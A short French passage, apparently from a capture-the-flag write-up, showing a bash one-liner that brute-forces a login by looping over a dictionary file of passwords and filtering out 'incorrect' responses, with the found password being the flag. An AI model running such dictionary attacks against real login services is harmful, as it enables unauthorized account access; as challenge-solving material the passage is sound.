Refaisons tourner notre script en précisant le login, en prenant le password dans le fichier trié, et en filtrant sur ncorr
````
for passwd in $(cat dictionnaire.txt); do echo $passwd; ./go_post LELOGIN $passwd | grep -v ncorr; done
````

Le flag est le password.
